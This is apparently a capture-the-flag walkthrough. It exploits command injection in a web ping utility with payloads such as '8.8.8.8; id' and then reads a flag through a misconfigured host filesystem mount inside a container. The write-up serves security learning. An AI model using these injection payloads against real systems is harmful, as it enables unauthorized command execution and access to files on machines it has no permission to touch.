# 🚩 CTF Walkthrough: The Nested Container

This walkthrough details how to find the flag in this challenge. The solution involves finding a command injection vulnerability and then discovering a misconfigured volume mount to escape the container.

---

## Step 1: Reconnaissance (Finding the Vulnerability)

1.  **Open the Web Page:**
    When you first load the challenge, you are presented with a simple "Network Ping Utility."

    

2.  **Test the Input:**
    The page asks for an IP address. This is a classic place to test for **Command Injection**. We can do this by adding a second command after a valid IP, separated by a semicolon (`;`).

3.  **Confirm Injection:**
    Let's use the `id` command to see who we are.

    * **Payload:** `8.8.8.8; id`
    * **Result:** The page will show the normal ping output, followed by the output of our `id` command:

        > ```
        > Pinging 8.8.8.8; id...
        > 
        > [ping output for 8.8.8.8]
        > 
        > uid=33(www-data) gid=33(www-data) groups=33(www-data)
        > ```

    This confirms we have **Remote Code Execution (RCE)** as the `www-data` user inside the web container.

---

## Step 2: Enumeration (Finding the Escape)

Now that we have RCE, we need to explore the container to see how we can escalate our privileges or find the flag.

1.  **Check the Filesystem:**
    Let's start by listing the contents of the root directory (`/`).

    * **Payload:** `8.8.8.8; ls -la /`
    * **Result:** The output will show a standard Linux filesystem. However, the `/mnt` directory might be interesting.

        > ```
        > ...
        > drwxr-xr-x   1 root root 4096 Nov  7 14:00 etc
        > drwxr-xr-x   1 root root 4096 Nov  7 14:00 home
        > drwxr-xr-x   1 root root 4096 Nov  7 14:00 mnt
        > ...
        > ```

2.  **Investigate `/mnt`:**
    Let's see what's inside the `/mnt` directory.

    * **Payload:** `8.8.8.8; ls -la /mnt`
    * **Result:** We find a single, suspiciously named directory: `host-fs`.

        > ```
        > ...
        > drwxr-xr-x 1 root root 4096 Nov  7 14:30 host-fs
        > ...
        > ```

3.  **Discover the Mount:**
    This is the key to the challenge. Let's see what's inside `host-fs`.

    * **Payload:** `8.8.8.8; ls -la /mnt/host-fs`
    * **Result:** We see an entire Linux root filesystem! This is the filesystem of the *outer container* (the "host") mounted inside our web container.

        > ```
        > ...
        > dr-xr-xr-x   1 root root 4096 Nov  7 14:30 bin
        > dr-xr-xr-x   1 root root 4096 Nov  7 14:30 etc
        > drwxr-xr-x   1 root root 4096 Nov  7 14:30 home
        > drwx------   1 root root 4096 Nov  7 14:30 root
        > drwxr-xr-x   1 root root 4096 Nov  7 14:30 var
        > ...
        > ```

---

## Step 3: Capturing the Flag

Now we just need to find the flag file within this mounted filesystem.

1.  **Try the Obvious:**
    A common place for flags is `/root`.

    * **Payload:** `8.8.8.8; cat /mnt/host-fs/root/flag.txt`
    * **Result:** This will fail (and show no output) because the `root` directory has permissions `drwx------`, meaning our `www-data` user cannot read it.

2.  **Look Elsewhere:**
    Let's look for a world-readable directory. The `/var` directory is a good candidate.

    * **Payload:** `8.8.8.8; ls -la /mnt/host-fs/var`
    * **Result:** We scan the file list and see the flag!

        > ```
        > ...
        > -r--r--r-- 1 root root   33 Nov  7 14:30 flag.txt
        > ...
        > ```

3.  **Read the Flag:**
    The file `flag.txt` is world-readable. We can now `cat` it to get our prize.

    * **Payload:** `8.8.8.8; cat /mnt/host-fs/var/flag.txt`
    * **Final Output:**

        > ```
        > Pinging 8.8.8.8; cat /mnt/host-fs/var/flag.txt...
        > 
        > [ping output for 8.8.8.8]
        > 
        > flag{n3st3d_c0nta1n3r_3sc4p3!}
        > ```

Challenge complete!